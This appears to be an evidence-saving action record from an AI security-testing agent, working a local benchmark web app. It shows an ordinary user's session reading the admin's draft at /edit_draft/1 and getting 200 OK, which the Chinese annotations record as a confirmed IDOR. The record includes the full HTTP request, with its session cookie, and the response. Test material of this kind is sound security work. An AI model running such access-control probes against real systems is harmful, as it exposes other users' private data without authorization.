# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","artifact_path":"/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-131651_pid1459893/aispace/1521_session_20261214_90254/task_plan-task63c3fdc6-32e0-498b-a3f9-d98baad50298_idor_越权验证读取他人与_admin_草稿/tool_calls/1_do_http_request_a7_get_edit_draft_1/combined_output.txt","command":"GET /edit_draft/1 (普通用户 raideruser01 session)","evidence_content":"越权读取他人（管理员）草稿对象（attempt=7 一手报文）。\n请求：\nGET /edit_draft/1 HTTP/1.1\nHost: 127.0.0.1:5003\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_2aU7w87yjB-.axTwYw.2VfkHzjeYMYaNU6dw1Ss4_Gc-JA\n响应：\nHTTP/1.1 200 OK\nServer: Werkzeug/3.0.6 Python/3.8.17\nDate: Mon, 14 Dec 2026 05:25:49 GMT\nContent-Type: text/html; charset=utf-8\nVary: Cookie\nConnection: close\nContent-Length: 1869\n\n页面：\u003ctitle\u003eEdit Draft\u003c/title\u003e，\u003cform method=\"POST\" action=\"/edit_draft/1\"\u003e\n`\u003clabel class=\"form-control-label\" for=\"title\"\u003eTitle\u003c/label\u003e\u003cinput class=\"form-control form-control-lg\" id=\"title\" maxlength=\"100\" minlength=\"1\" name=\"title\" required type=\"text\" value=\"admin_draft\"\u003e`\n`\u003ctextarea class=\"form-control form-control-lg\" id=\"content\" name=\"content\" required\u003e` 内容为空\n\n含义：普通账号 raideruser01 读取到属于 admin 的草稿（id=1，title=admin_draft），返回 200 而非 403，IDOR 成立。","evidence_id":"idor_other_user_draft_attempt7","identifier":"save_idor_other_user_draft_attempt7","tool_call_id":"call_00_n12cu2j26aadbicau0l2414n","tool_name":"do_http_request"}
```

